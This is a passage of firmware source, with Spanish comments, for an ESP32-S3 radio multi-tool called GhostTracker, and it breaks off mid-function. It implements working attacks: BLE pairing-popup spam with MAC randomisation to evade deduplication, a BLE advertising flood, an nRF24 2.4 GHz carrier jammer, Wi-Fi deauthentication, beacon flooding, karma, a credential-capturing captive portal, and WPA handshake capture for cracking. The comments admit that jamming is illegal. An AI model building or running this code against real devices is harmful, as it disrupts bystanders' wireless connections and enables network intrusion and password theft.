  if (pcapSrv) pcapSrv->stop();
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_STA);
  if (g_mode == "pcap") g_mode = "idle";
}
static void pcapTick() {
  if (!pcapCli || !pcapCli.connected()) {       // aceptar cliente nuevo
    WiFiClient c = pcapSrv->available();
    if (c) { pcapCli = c; pcapCli.setNoDelay(true); pcapHdrSent = false; }
  }
  if (!pcapCli || !pcapCli.connected()) return;
  if (!pcapHdrSent) { pcapSendGlobalHdr(); pcapHdrSent = true; }
  int guard = 0;
  while (pcapTail != pcapHead && guard++ < 32) { // drenar algunos registros por tick
    uint16_t tl = pcapTail;
    uint16_t len = pcapBuf[tl] | (pcapBuf[(tl + 1) & PCAP_MASK] << 8);
    uint8_t tmp[PCAP_SNAP]; if (len > PCAP_SNAP) len = PCAP_SNAP;
    uint16_t r = (tl + 2) & PCAP_MASK;
    for (uint16_t i = 0; i < len; i++) { tmp[i] = pcapBuf[r]; r = (r + 1) & PCAP_MASK; }
    uint32_t ms = millis();
    uint8_t rec[16];
    uint32_t sec = ms / 1000, usec = (ms % 1000) * 1000;
    memcpy(rec + 0, &sec, 4); memcpy(rec + 4, &usec, 4);
    uint32_t l = len; memcpy(rec + 8, &l, 4); memcpy(rec + 12, &l, 4);
    pcapCli.write(rec, 16); pcapCli.write(tmp, len);
    pcapBytes += 16 + len;
    pcapTail = (tl + 2 + len) & PCAP_MASK;
  }
}

// ===================== BLE spam (Apple / Google Fast Pair / Windows SwiftPair) =====================
// Rotación rápida de advertisements que disparan popups de emparejamiento.
// SOLO sobre tus propios dispositivos (molestia). La dirección MAC no se randomiza
// (el wrapper no lo expone) → algunos equipos deduplican el popup.
static bool bleSpam = false; static uint32_t bleSpamLast = 0;
static int  bleSpamMode = 0;   // 0=all 1=apple 2=google 3=win
static const uint8_t appleModels[] = {0x02,0x0e,0x03,0x0f,0x13,0x14,0x0a,0x0b,0x0c,0x11,0x10,0x05,0x06};

// Restaura el advertising NUS (igual que BLEStream internamente) tras hijackear adv.
static void restoreBleAdv() {
  BLE.setOwnAddressType(BTAddress::Public);   // vuelve a la MAC fija (app reconecta)
  BLEAdvertising adv = BLE.getAdvertising();
  adv.stop();
  adv.reset();
  adv.setName("GhostTracker");
  adv.addServiceUUID(BLEUUID("6E400001-B5A3-F393-E0A9-E50E24DCCA9E"));
  adv.setType(BLEAdvType::ConnectableScannable);
  adv.start();
}

// randomiza la MAC (static random: 2 bits altos = 1) -> cada popup = "equipo nuevo",
// evita el dedup de iOS/Android que ocultaba los spams repetidos.
static void bleRandomizeMac() {
  uint8_t a[6];
  for (int i = 0; i < 6; i++) a[i] = (uint8_t)random(256);
  a[5] |= 0xC0;
  BLE.setOwnAddressType(BTAddress::Random);
  BLE.setOwnAddress(BTAddress(a, BTAddress::Random));
}

// Model IDs REALES (los aleatorios los ignoran iOS/Android modernos).
// Apple proximity-pair (2 bytes, van MSB-first en el stream):
static const uint16_t applePP[] = {
  0x0220,0x0F20,0x1320,0x0E20,0x1420,0x0A20,0x0B20,0x0C20,0x1120,0x1220,0x0620,0x0320 };
// Google Fast Pair (3 bytes) que disparan el popup "Dispositivo cerca".
// Lista amplia de model IDs reales -> rotar muchos evita el rate-limit/dedup de Android.
static const uint32_t gfpModels[] = {
  0xCD8256,0x0E30C3,0x02AA91,0x02D815,0x491CA4,0x05A9BC,0x92BBBD,0x000006,0x0000F0,
  0x821F66,0x718FA4,0xF52494,0x038B91,0xD446A7,0xCC2A1E,0x2D7A23,0x0002F9,0x02C95D,
  0x02DD8C,0x02E2A9,0x02BEEF,0x0003F6,0x00000C,0x00000A,0x1E8B49,0x9C4058,0xB33BB3,
  0xCE948F,0x0577B1,0x02CFD7,0x0043BB,0x00448F,0x8D1314,0x3C9197,0x3A0E4E,0x3ABBBB,
  0x011242,0x01E5CE,0x0123EF,0x0024C6,0x8E303A,0x60C01A };

static void bleSpamTick() {
  bleRandomizeMac();
  BLEAdvertising adv = BLE.getAdvertising();
  BLEAdvertisementData d;
  int cat = bleSpamMode ? bleSpamMode : (int)(random(1, 4));
  BLEAdvType at = BLEAdvType::NonConnectable;
  if (cat == 1) {                       // Apple proximity-pair (sin flags: adv de 31 bytes justo)
    uint16_t m = applePP[random(sizeof(applePP) / sizeof(applePP[0]))];
    uint8_t p[] = {0x07,0x19,0x07,(uint8_t)(m >> 8),(uint8_t)(m & 0xFF),
                   0x55,(uint8_t)random(256),0x30,0x01,0x00,0x00,0x45,
                   0x12,0x12,0x12,0,0,0,0,0,0,0,0,0,0,0,0};
    d.setManufacturerData(0x004C, p, sizeof p);
  } else if (cat == 2) {                // Google Fast Pair: CONECTABLE + model id real
    d.setFlags(BLEAdvFlag::GeneralDisc | BLEAdvFlag::BrEdrNotSupported);
    uint32_t m = gfpModels[random(sizeof(gfpModels) / sizeof(gfpModels[0]))];
    uint8_t sd[] = {(uint8_t)(m >> 16),(uint8_t)(m >> 8),(uint8_t)m};
    d.setServiceData(BLEUUID((uint16_t)0xFE2C), sd, sizeof sd);
    at = BLEAdvType::ConnectableScannable;   // Fast Pair exige anuncio conectable
  } else {                              // Windows SwiftPair (MS 0x0006)
    d.setFlags(BLEAdvFlag::GeneralDisc | BLEAdvFlag::BrEdrNotSupported);
    uint8_t p[] = {0x03,0x00,0x80,(uint8_t)random(256)};
    d.setManufacturerData(0x0006, p, sizeof p);
  }
  adv.stop();
  adv.setType(at);
  adv.setAdvertisementData(d);
  adv.start();
}

// ===================== BLE jammer (flood de advertising) =====================
// NO es un jammer de RF real (el ESP32-S3 no puede): inunda los 3 canales de
// advertising BLE con paquetes aleatorios a alta tasa, degradando el scan/pairing
// de dispositivos BLE cercanos. OJO: ES BLE-ONLY -> NO afecta audio Bluetooth
// Classic (la mayoría de los auriculares). Solo sobre tus propios equipos.
static bool bleJam = false; static uint32_t bleJamLast = 0;
static void bleJamTick() {
  BLEAdvertising adv = BLE.getAdvertising();
  BLEAdvertisementData d;
  d.setFlags(BLEAdvFlag::GeneralDisc | BLEAdvFlag::BrEdrNotSupported);
  uint8_t p[24];
  for (uint8_t i = 0; i < sizeof p; i++) p[i] = (uint8_t)random(256);
  d.setManufacturerData((uint16_t)random(0x10000), p, sizeof p);
  adv.stop();
  adv.setType(BLEAdvType::NonConnectable);
  adv.setAdvertisementData(d);
  adv.start();
}

// ===================== nRF24L01+ jammer (hardware EXTERNO) =====================
// Jammer de PORTADORA 2.4GHz: pone el nRF24 en onda continua (CONT_WAVE) y barre
// canales para tapar el salto de frecuencia de BT Classic/BLE/WiFi. REQUIERE el
// modulo nRF24L01+ cableado (SCK/MOSI/MISO del LoRa + CSN/CE). AUTODETECCION: si no
// responde en SPI, los comandos rf24.* quedan deshabilitados.
// OJO: es INDISCRIMINADO (tira todo 2.4GHz, incluida la propia BLE de la app) y
// operar un jammer es ilegal en la mayoria de las jurisdicciones -> SOLO banco aislado.
static bool rf24Present = false, rf24Jam = false;
static uint32_t rf24JamUntil = 0, rf24HopLast = 0;
static uint8_t  rf24Ch = 2, rf24ChLo = 2, rf24ChHi = 80;   // 2402-2480MHz (banda BT)

static inline void rf24W(uint8_t reg, uint8_t val) {
  loraSPI.beginTransaction(SPISettings(8000000, MSBFIRST, SPI_MODE0));
  digitalWrite(PIN_RF24_CSN, LOW);
  loraSPI.transfer(0x20 | (reg & 0x1F)); loraSPI.transfer(val);
  digitalWrite(PIN_RF24_CSN, HIGH);
  loraSPI.endTransaction();
}
static inline uint8_t rf24R(uint8_t reg) {
  loraSPI.beginTransaction(SPISettings(8000000, MSBFIRST, SPI_MODE0));
  digitalWrite(PIN_RF24_CSN, LOW);
  loraSPI.transfer(reg & 0x1F); uint8_t v = loraSPI.transfer(0xFF);
  digitalWrite(PIN_RF24_CSN, HIGH);
  loraSPI.endTransaction();
  return v;
}
static inline void rf24Flush() {  // FLUSH_TX
  loraSPI.beginTransaction(SPISettings(8000000, MSBFIRST, SPI_MODE0));
  digitalWrite(PIN_RF24_CSN, LOW); loraSPI.transfer(0xE1); digitalWrite(PIN_RF24_CSN, HIGH);
  loraSPI.endTransaction();
}
static void rf24Init() {
  pinMode(PIN_RF24_CSN, OUTPUT); digitalWrite(PIN_RF24_CSN, HIGH);
  pinMode(PIN_RF24_CE,  OUTPUT); digitalWrite(PIN_RF24_CE,  LOW);
  delay(5);
  // deteccion: RF_CH (0x05) es R/W -> escribo un patron y leo de vuelta
  rf24W(0x05, 0x4C); bool a = (rf24R(0x05) == 0x4C);
  rf24W(0x05, 0x33); bool b = (rf24R(0x05) == 0x33);
  rf24Present = a && b;
  if (rf24Present) { rf24W(0x00, 0x00); }   // CONFIG: power down hasta que se pida
}
static void rf24JamStart(uint32_t secs) {
  digitalWrite(PIN_RF24_CE, LOW);
  rf24W(0x00, 0x02);           // CONFIG: PWR_UP=1, PRIM_RX=0 (TX)
  delayMicroseconds(1500);     // Tpd2stby
  rf24W(0x06, 0x96);           // RF_SETUP: CONT_WAVE(0x80)|PLL_LOCK(0x10)|RF_PWR max(0x06)
  rf24Flush();
  rf24Ch = rf24ChLo;
  rf24W(0x05, rf24Ch);
  digitalWrite(PIN_RF24_CE, HIGH);   // arranca la portadora
  rf24Jam = true; rf24JamUntil = millis() + secs * 1000UL; rf24HopLast = 0;
  g_mode = "rf24.jam";
}
static void rf24JamStop() {
  digitalWrite(PIN_RF24_CE, LOW);
  rf24W(0x06, 0x0E);           // RF_SETUP sin CONT_WAVE
  rf24W(0x00, 0x00);           // power down
  rf24Jam = false; g_mode = "idle";
}
static void rf24JamTick() {
  if (millis() > rf24JamUntil) { rf24JamStop(); emit("OK|rf24.jam auto-stop (timeout)"); return; }
  if (millis() - rf24HopLast < 2) return;     // barrido rapido de canales
  rf24HopLast = millis();
  rf24Ch++; if (rf24Ch > rf24ChHi) rf24Ch = rf24ChLo;
  rf24W(0x05, rf24Ch);
}

// ===================== Wardrive =====================
static bool wardriveActive = false; static uint32_t wardriveLast = 0;

// ===================== Comandos =====================
// Scan WiFi ASÍNCRONO (bloqueante cuelga el loop por coexistencia con BLE).
static bool wifiScanning = false;
static int  wifiScanPurpose = 0;   // 0=wifi.scan, 1=wardrive
static void startWifiScan(int purpose) {
  if (wifiScanning) return;
  esp_wifi_set_promiscuous(false);  // promiscuo rompe el scan
  g_mode = purpose ? "wardrive" : "wifi.scan";
  WiFi.scanDelete();
  WiFi.scanNetworks(true, true);    // async=true, show_hidden=true
  wifiScanning = true; wifiScanPurpose = purpose;
}
// store de APs para el picker de la pantalla (standalone)
UiAp g_uiAp[UI_AP_MAX];
volatile int  g_uiApCount = 0;
volatile bool g_uiScanDone = false;

static void pollWifiScan() {
  if (!wifiScanning) return;
  int n = WiFi.scanComplete();
  if (n == WIFI_SCAN_RUNNING) return;
  if (n < 0) { wifiScanning = false; WiFi.scanDelete(); emit("ERR|wifi.scan fail");
               if (!wardriveActive) g_mode = "idle"; g_uiScanDone = true; return; }
  if (wifiScanPurpose == 0) {
    int m = 0;
    for (int i = 0; i < n; i++) {
      emitf("AP|%d|%s|%d|%d|%s|%s", i, WiFi.SSID(i).c_str(), WiFi.channel(i), WiFi.RSSI(i),
            WiFi.encryptionType(i) == WIFI_AUTH_OPEN ? "OPEN" : "ENC", WiFi.BSSIDstr(i).c_str());
      if (m < UI_AP_MAX) {               // guardar para la pantalla
        snprintf(g_uiAp[m].ssid, sizeof g_uiAp[m].ssid, "%s",
                 WiFi.SSID(i).length() ? WiFi.SSID(i).c_str() : "<oculto>");
        snprintf(g_uiAp[m].bssid, sizeof g_uiAp[m].bssid, "%s", WiFi.BSSIDstr(i).c_str());
        g_uiAp[m].ch = WiFi.channel(i); g_uiAp[m].rssi = WiFi.RSSI(i);
        g_uiAp[m].open = (WiFi.encryptionType(i) == WIFI_AUTH_OPEN);
        m++;
      }
    }
    g_uiApCount = m; g_uiScanDone = true;
    emitf("OK|wifi.scan.done=%d", n);
  } else {
    for (int i = 0; i < n; i++)
      emitf("WARDRIVE|%s|%s|%d|%d|%s|%s|%s", WiFi.SSID(i).c_str(), WiFi.BSSIDstr(i).c_str(),
            WiFi.channel(i), WiFi.RSSI(i), g_latStr.c_str(), g_lonStr.c_str(), g_utcStr.c_str());
  }
  WiFi.scanDelete();
  wifiScanning = false;
  if (wifiScanPurpose == 0 && !wardriveActive) g_mode = "idle";
}
// --- API para el picker de la pantalla (deauth/portal sin teléfono) ---
void ui_start_scan() {
  g_uiScanDone = false;
  if (wifiScanning) { wifiScanPurpose = 0; return; }  // reusar scan en curso (p.ej. wardrive)
  startWifiScan(0);
}
void ui_deauth(int idx) {
  if (idx < 0 || idx >= g_uiApCount) return;
  String bs = g_uiAp[idx].bssid;
  cmd_dispatch("wifi.allow " + bs);
  cmd_dispatch("wifi.deauth.start " + bs + " " + String(g_uiAp[idx].ch));
}
void ui_portal(int idx) {
  if (idx < 0 || idx >= g_uiApCount) return;
  String ss = g_uiAp[idx].ssid;
  if (ss == "<oculto>" || ss.length() == 0) ss = "WiFi-Gratis";
  cmd_dispatch("wifi.portal.start " + ss);
}
// --- Karma -> Portal en pantalla (standalone) ---
void ui_karma_start() { karmaList.clear(); startSniffer(0); karmaActive = true; g_mode = "karma"; }
int ui_karma_count() { return (int)karmaList.size(); }
const char* ui_karma_ssid(int i) { return (i >= 0 && i < (int)karmaList.size()) ? karmaList[i].ssid.c_str() : ""; }
const char* ui_karma_mac(int i)  { return (i >= 0 && i < (int)karmaList.size()) ? karmaList[i].mac : ""; }
void ui_karma_to_portal(int i) {
  if (i < 0 || i >= (int)karmaList.size()) return;
  String s = karmaList[i].ssid;                 // capturar antes de limpiar
  karmaActive = false; stopSniffer();
  cmd_dispatch("wifi.portal.start " + s);       // el portal clona el SSID que pidió el cliente
}

static void doBleScan() {
  // El scan central bloquea el loop y es inestable con un central (app) conectado:
  // lo rechazamos para no colgar la placa. Escaneá BLE desde la app del telefono.
  if (g_bleConnected) {
    emit("ERR|ble.scan no disponible con la app conectada (inestable). Escaneá BLE desde el telefono.");
    return;
  }
  g_mode = "ble.scan";
  BLEScan scan = BLE.getScan();
  scan.setActiveScan(true); scan.setInterval(100); scan.setWindow(99); scan.setFilterDuplicates(true);
  BLEScan::Results res = scan.startBlocking(5000);
  int i = 0;
  for (const BLEAdvertisedDevice& d : res) {
    emitf("BLE|%d|%s|%d|%s", i++, d.haveName() ? d.getName().c_str() : "(n/a)",
          d.getRSSI(), d.getAddress().toString().c_str());
  }
  emitf("OK|ble.scan.done=%d (acercá un dispositivo BLE: antena PCB interna)", i);
  g_mode = "idle";
}

void cmd_dispatch(const String& raw) {
  String line = raw; line.trim();
  if (line.isEmpty()) return;
  int sp = line.indexOf(' ');
  String cmd = sp < 0 ? line : line.substring(0, sp);
  String arg = sp < 0 ? ""   : line.substring(sp + 1);
  arg.trim();

  if (cmd == "sys.info") {
    emitf("OK|model=GhostTracker fw=%s chip=ESP32-S3 mac=%s lora=%d rf24=%d", FW_VERSION, WiFi.macAddress().c_str(), loraOk ? 1 : 0, rf24Present ? 1 : 0);
  } else if (cmd == "sys.status") {
    emitf("OK|up=%lu ble=%d gpsfix=%d sats=%d mode=%s",
          millis()/1000, g_bleConnected ? 1 : 0, g_gpsFix, g_gpsSats, g_mode.c_str());
  } else if (cmd == "help") {
    emit("OK|cmds: sys.info sys.status wifi.scan wifi.sniff.start[ch|hop]/stop wifi.portal.start<ssid>/stop wifi.allow wifi.deauth.start/stop wifi.beacon.start/stop wifi.karma.start/stop wifi.pcap.start[ch]/stop/stat wifi.beacon.flood/.stop sys.batt ble.scan ble.track ble.spam.start[apple|google|win|all][ near]/stop ble.jam.start/stop rf24.jam.start[sec]/stop rf24.test lora.rssi lora.scan lora.ping lora.sniff.start/stop lora.tx lora.freq mesh.start[freq]/stop ir.rx/send(off) nfc.scan(off) subghz.rx/scan(off) gps.status gps.nmea.start/stop war.start/stop");

  } else if (cmd == "wifi.scan") { startWifiScan(0);
  } else if (cmd == "wifi.allow") {
    String up = arg; up.toUpperCase();
    uint8_t t[6];
    if (parseBssid(up, t)) { allowlist.push_back(up); emitf("OK|allow+ %s", up.c_str()); }
    else emit("ERR|wifi.allow: bssid invalido");
  } else if (cmd == "wifi.allow.list") {
    emitf("OK|allowlist=%d", (int)allowlist.size());
    for (auto& b : allowlist) emit(String("ALLOW|") + b);
  } else if (cmd == "wifi.deauth.start") {
    int sp2 = arg.indexOf(' ');
    String bs = sp2 < 0 ? arg : arg.substring(0, sp2);
    int ch = sp2 < 0 ? 0 : arg.substring(sp2 + 1).toInt();
    String up = bs; up.toUpperCase();
    if (!inAllowlist(up)) { emit("ERR|deauth: bssid no permitido (usa wifi.allow)"); return; }
    if (!parseBssid(up, deauthBssid)) { emit("ERR|deauth: bssid invalido"); return; }
    deauthCh = ch > 0 ? ch : 1; deauthActive = true; g_mode = "deauth";
    WiFi.setSleep(false);             // sin modem-sleep: la radio no duerme entre ráfagas
    esp_wifi_set_promiscuous(true);   // requerido para inyección 80211_tx
    emitf("OK|deauth.start %s ch%d", up.c_str(), deauthCh);
  } else if (cmd == "wifi.deauth.stop") {
    deauthActive = false; g_mode = "idle"; esp_wifi_set_promiscuous(false); WiFi.setSleep(true); emit("OK|deauth.stop");
  } else if (cmd == "wifi.beacon.start") {
    beaconSsids.clear();
    int start = 0;
    while (start < (int)arg.length()) {
      int c = arg.indexOf(',', start);
      String s = c < 0 ? arg.substring(start) : arg.substring(start, c);
      s.trim(); if (s.length()) beaconSsids.push_back(s);
      if (c < 0) break; start = c + 1;
    }
    if (beaconSsids.empty()) beaconSsids.push_back("GhostTest");
    beaconActive = true; g_mode = "beacon";
    esp_wifi_set_promiscuous(true);
    emitf("OK|beacon.start n=%d", (int)beaconSsids.size());
  } else if (cmd == "wifi.beacon.stop") {
    beaconActive = false; g_mode = "idle"; esp_wifi_set_promiscuous(false); emit("OK|beacon.stop");
  } else if (cmd == "wifi.sniff.start") {
    int ch = arg == "hop" || arg.isEmpty() ? 0 : arg.toInt();
    startSniffer(ch);
    emitf("OK|sniff.start ch=%s", ch > 0 ? String(ch).c_str() : "hop(1/6/11)");
  } else if (cmd == "wifi.sniff.stop") {
    stopSniffer(); emit("OK|sniff.stop");
  } else if (cmd == "wifi.karma.start") {
    karmaList.clear(); startSniffer(0); karmaActive = true; g_mode = "karma";
    emit("OK|karma.start (cosecha probes+MAC y los beaconea)");
  } else if (cmd == "wifi.karma.stop") {
    karmaActive = false; stopSniffer(); g_mode = "idle";
    emitf("OK|karma.stop ssids=%d", (int)karmaList.size()); karmaList.clear();
  } else if (cmd == "wifi.karma.list") {
    emitf("OK|karma.list=%d", (int)karmaList.size());
    for (auto& k : karmaList) emitf("KARMA|%s|%s", k.mac, k.ssid.c_str());
  } else if (cmd == "wifi.pcap.start") {
    int ch = arg.length() ? arg.toInt() : 1;
    pcapEapolOnly = false; startPcap(ch);
    emitf("OK|pcap.start ap=GhostTracker-PCAP pass=ghostcap1234 ch=%d tcp=%s:4444",
          pcapCh, WiFi.softAPIP().toString().c_str());
  } else if (cmd == "wifi.pcap.stop") {
    stopPcap();
    emitf("OK|pcap.stop pkts=%lu bytes=%lu drop=%lu",
          (unsigned long)pcapPkts, (unsigned long)pcapBytes, (unsigned long)pcapDrop);
  } else if (cmd == "wifi.handshake.start") {    // captura SOLO EAPOL (+beacons) -> crackeo
    int ch = arg.length() ? arg.toInt() : 1;
    pcapEapolOnly = true; startPcap(ch);
    emitf("OK|handshake.start ap=GhostTracker-PCAP pass=ghostcap1234 ch=%d tcp=%s:4444 (solo EAPOL)",
          pcapCh, WiFi.softAPIP().toString().c_str());
  } else if (cmd == "wifi.handshake.stop") {
    stopPcap(); pcapEapolOnly = false;
    emitf("OK|handshake.stop eapol=%lu pkts=%lu", (unsigned long)pcapEapol, (unsigned long)pcapPkts);
  } else if (cmd == "wifi.handshake.stat") {
    emitf("OK|handshake eapol=%lu pkts=%lu cli=%d", (unsigned long)pcapEapol,
          (unsigned long)pcapPkts, (pcapCli && pcapCli.connected()) ? 1 : 0);
  } else if (cmd == "wifi.beacon.flood") {
    floodActive = true; g_mode = "flood"; emit("OK|beacon.flood.start (SSIDs aleatorios)");
  } else if (cmd == "wifi.beacon.flood.stop") {
    floodActive = false; g_mode = "idle"; esp_wifi_set_promiscuous(false); emit("OK|beacon.flood.stop");
  } else if (cmd == "wifi.sniff.toggle") {          // para el menu de 1 boton
    if (wifiSniff) { stopSniffer(); g_mode = "idle"; emit("OK|sniff.stop"); }
    else { startSniffer(0); emit("OK|sniff.start ch=hop(1/6/11)"); }
  } else if (cmd == "wifi.karma.toggle") {
    if (karmaActive) { karmaActive = false; stopSniffer(); g_mode = "idle";
      emitf("OK|karma.stop ssids=%d", (int)karmaList.size()); karmaList.clear(); }
    else { karmaList.clear(); startSniffer(0); karmaActive = true; g_mode = "karma"; emit("OK|karma.start"); }
  } else if (cmd == "wifi.beacon.flood.toggle") {
    if (floodActive) { floodActive = false; g_mode = "idle"; esp_wifi_set_promiscuous(false); emit("OK|beacon.flood.stop"); }
    else { floodActive = true; g_mode = "flood"; emit("OK|beacon.flood.start"); }
  } else if (cmd == "wifi.pcap.stat") {
    emitf("OK|pcap pkts=%lu bytes=%lu drop=%lu cli=%d",
          (unsigned long)pcapPkts, (unsigned long)pcapBytes, (unsigned long)pcapDrop,
          (pcapCli && pcapCli.connected()) ? 1 : 0);
  } else if (cmd == "wifi.portal.tpl") {
    if (arg.length()) { int n = arg.toInt(); if (n >= 0 && n < PORTAL_TPL_N) portalTpl = n; }
    emitf("OK|portal.tpl=%d %s", portalTpl, PORTAL_NAMES[portalTpl]);
    for (int i = 0; i < PORTAL_TPL_N; i++) emitf("PTPL|%d|%s%s", i, PORTAL_NAMES[i], i==portalTpl?" *":"");
  } else if (cmd == "wifi.portal.start") {
    startPortal(arg);
    emitf("OK|portal.start ssid=%s ip=%s tpl=%s", portalSsid.c_str(), WiFi.softAPIP().toString().c_str(), PORTAL_NAMES[portalTpl]);
  } else if (cmd == "wifi.portal.stop") {
    stopPortal();
    emitf("OK|portal.stop clientes=%lu capturas=%lu",
          (unsigned long)portalClients, (unsigned long)portalCaptures);

  } else if (cmd == "sys.batt") {
    pinMode(PIN_VBAT_CTRL, OUTPUT); digitalWrite(PIN_VBAT_CTRL, HIGH); delay(50);
    int mv = 0; for (int k = 0; k < 8; k++) mv += analogReadMilliVolts(PIN_VBAT_ADC);
    mv /= 8;
    digitalWrite(PIN_VBAT_CTRL, LOW);
    float v = mv * 4.9f / 1000.0f;              // divisor ~4.9 (a calibrar en HW)
    int pct = (int)constrain((v - 3.3f) / (4.2f - 3.3f) * 100.0f, 0.0f, 100.0f);
    emitf("OK|batt=%.2fV (~%d%%) adc=%dmV", v, pct, mv);
  } else if (cmd == "sys.off" || cmd == "sys.sleep") {
    emit("OK|apagando (deep sleep). RESET o boton USER para encender.");
    disp_shutdown();
    delay(1500);
    digitalWrite(PIN_TFT_BL, LOW);                       // backlight off
    pinMode(PIN_VEXT, OUTPUT); digitalWrite(PIN_VEXT, LOW);  // corta riel GNSS + TFT
    esp_wifi_stop();
    delay(60);
    // despertar con el boton USER (GPIO0, activo en bajo)
    esp_sleep_enable_ext1_wakeup(1ULL << PIN_USER_SW, ESP_EXT1_WAKEUP_ANY_LOW);
    esp_deep_sleep_start();
  } else if (cmd == "ble.track") {
    if (g_bleConnected) { emit("ERR|ble.track no disponible con la app conectada (inestable)."); return; }
    g_mode = "ble.track";
    BLEScan scan = BLE.getScan();
    scan.setActiveScan(true); scan.setInterval(100); scan.setWindow(99); scan.setFilterDuplicates(true);
    BLEScan::Results res = scan.startBlocking(6000);
    int n = 0, tk = 0;
    for (const BLEAdvertisedDevice& d : res) {
      n++; const char* kind = nullptr;
      if (d.haveManufacturerData()) {
        size_t ml; const uint8_t* m = d.getManufacturerData(&ml);
        if (ml >= 3 && m[0] == 0x4C && m[1] == 0x00) {       // Apple
          if (m[2] == 0x12) kind = "AirTag/FindMy(separado)";
          else if (m[2] == 0x07) kind = "Apple-FindMy";
          else if (m[2] == 0x10) kind = "Apple-nearby";
        } else if (ml >= 2 && m[0] == 0x75 && m[1] == 0x00) kind = "Samsung-SmartTag?";
      }
      if (!kind && d.haveServiceUUID()) {
        for (size_t i = 0; i < d.getServiceUUIDCount(); i++) {
          String u = d.getServiceUUID(i).toString(); u.toLowerCase();
          if (u.indexOf("feed") >= 0 || u.indexOf("feec") >= 0) kind = "Tile";
          else if (u.indexOf("fd5a") >= 0) kind = "Chipolo?";
        }
      }
      if (kind) { tk++; emitf("TRACK|%s|%d|%s", kind, d.getRSSI(), d.getAddress().toString().c_str()); }
    }
    emitf("OK|ble.track.done scan=%d trackers=%d", n, tk);
    g_mode = "idle";
  } else if (cmd == "ble.scan") { doBleScan();
  } else if (cmd == "ble.spam.start") {
    bool nearOnly = arg.indexOf("near") >= 0;   // "solo mi telefono" = baja potencia
    String m = arg; m.replace("near", ""); m.trim();
    bleSpamMode = m == "apple" ? 1 : m == "google" ? 2 : m == "win" ? 3 : 0;
    BLE.setPower(nearOnly ? -21 : 9);           // -21dBm: solo ~10-20cm | 9dBm: amplio
    bleSpam = true; g_mode = "ble.spam";
    emitf("OK|ble.spam.start modo=%s alcance=%s", m.length() ? m.c_str() : "all",
          nearOnly ? "cerca(baja-pot)" : "amplio");
  } else if (cmd == "ble.spam.stop") {
    bleSpam = false; BLE.setPower(3); restoreBleAdv(); g_mode = "idle"; emit("OK|ble.spam.stop");
  } else if (cmd == "ble.spam.toggle") {            // menu: spam ALL (Apple+Google+Win, amplio)
    if (bleSpam) { bleSpam = false; BLE.setPower(3); restoreBleAdv(); g_mode = "idle"; emit("OK|ble.spam.stop"); }
    else { bleSpamMode = 0; BLE.setPower(9); bleSpam = true; g_mode = "ble.spam"; emit("OK|ble.spam.start all"); }
  } else if (cmd == "ble.jam.start") {
    BLE.setPower(9); bleJam = true; g_mode = "ble.jam";
    emit("OK|ble.jam.start (flood adv BLE; NO afecta audio BT Classic; solo equipo propio)");
  } else if (cmd == "ble.jam.stop") {
    bleJam = false; BLE.setPower(3); restoreBleAdv(); g_mode = "idle"; emit("OK|ble.jam.stop");
  } else if (cmd == "ble.jam.toggle") {   // para el boton fisico del menu
    if (bleJam) { bleJam = false; BLE.setPower(3); restoreBleAdv(); g_mode = "idle"; emit("OK|ble.jam.stop"); }
    else { BLE.setPower(9); bleJam = true; g_mode = "ble.jam"; emit("OK|ble.jam.start (flood adv BLE)"); }
  } else if (cmd == "rf24.jam.start") {
    if (!rf24Present) { emit("ERR|rf24: no detectado (modulo nRF24 no cableado o pines mal; ver HARDWARE.md)"); return; }
    uint32_t secs = arg.toInt(); if (secs < 1 || secs > 120) secs = 15;
    rf24JamStart(secs);
    emitf("OK|rf24.jam.start %lus ch=%u-%u (INDISCRIMINADO: tira BLE/WiFi/BT cercano, incluida esta app)", secs, rf24ChLo, rf24ChHi);
  } else if (cmd == "rf24.jam.stop") {
    if (rf24Jam) { rf24JamStop(); emit("OK|rf24.jam.stop"); } else emit("OK|rf24.jam ya detenido");
  } else if (cmd == "rf24.test") {
    rf24Init();
    emitf("OK|rf24 presente=%d (CSN=%d CE=%d, bus SPI LoRa)", rf24Present ? 1 : 0, PIN_RF24_CSN, PIN_RF24_CE);

  } else if (cmd == "lora.rssi") {
    if (!loraOk) { emit("ERR|lora: no init"); return; }
    emitf("OK|lora.rssi=%.1f freq=%.1f", radio.getRSSI(), loraFreqMHz);
  } else if (cmd == "lora.freq") {
    float f = arg.toFloat();
    if (f < 150.0 || f > 960.0) { emit("ERR|lora.freq: fuera de rango (150-960 MHz)"); return; }
    loraFreqMHz = f; radio.setFrequency(loraFreqMHz);
    emitf("OK|lora.freq=%.1f", loraFreqMHz);
  } else if (cmd == "lora.sniff.start" || cmd == "lora.sniff.toggle") {
    if (!loraOk) { emit("ERR|lora: no init"); return; }
    if (cmd.endsWith("toggle") && loraSniff) { loraSniff = false; radio.standby(); g_mode = "idle"; emit("OK|lora.sniff.stop"); return; }
    radio.setDio1Action(onLoraDio); radio.startReceive();
    loraSniff = true; g_mode = "lora.sniff"; emit("OK|lora.sniff.start");
  } else if (cmd == "lora.sniff.stop") {
    loraSniff = false; radio.standby(); g_mode = "idle"; emit("OK|lora.sniff.stop");
  } else if (cmd == "lora.tx") {
    if (!loraOk) { emit("ERR|lora: no init"); return; }
    int st = radio.transmit(arg.c_str());
    emitf("OK|lora.tx=%d", st);
    if (loraSniff) radio.startReceive();
  } else if (cmd == "lora.scan") {
    if (!loraOk) { emit("ERR|lora: no init"); return; }
    float a = 902, b = 928, step = 2;
    if (arg.length()) {                         // "start end step"
      int s1 = arg.indexOf(' '); int s2 = s1 >= 0 ? arg.indexOf(' ', s1 + 1) : -1;
      if (s1 > 0) { a = arg.substring(0, s1).toFloat();
        b = (s2 > 0 ? arg.substring(s1 + 1, s2) : arg.substring(s1 + 1)).toFloat();
        if (s2 > 0) step = arg.substring(s2 + 1).toFloat(); }
    }
    if (a < 150) a = 150; if (b > 960) b = 960; if (step < 0.5) step = 0.5;
    emitf("OK|lora.scan %.1f-%.1f step %.1f", a, b, step);
    for (float f = a; f <= b + 0.01; f += step) {
      radio.setFrequency(f); radio.startReceive(); delay(6);
      emitf("LSPEC|%.1f|%.1f", f, radio.getRSSI(false));
    }
    radio.standby(); radio.setFrequency(loraFreqMHz);
    if (loraSniff) radio.startReceive();
    emit("OK|lora.scan.done");
  } else if (cmd == "lora.ping") {
    if (!loraOk) { emit("ERR|lora: no init"); return; }
    bool wasSniff = loraSniff;
    radio.setDio1Action(onLoraDio);
    uint32_t t0 = millis();
    radio.transmit((String("PING:") + t0).c_str());
    loraRxFlag = false; radio.startReceive();
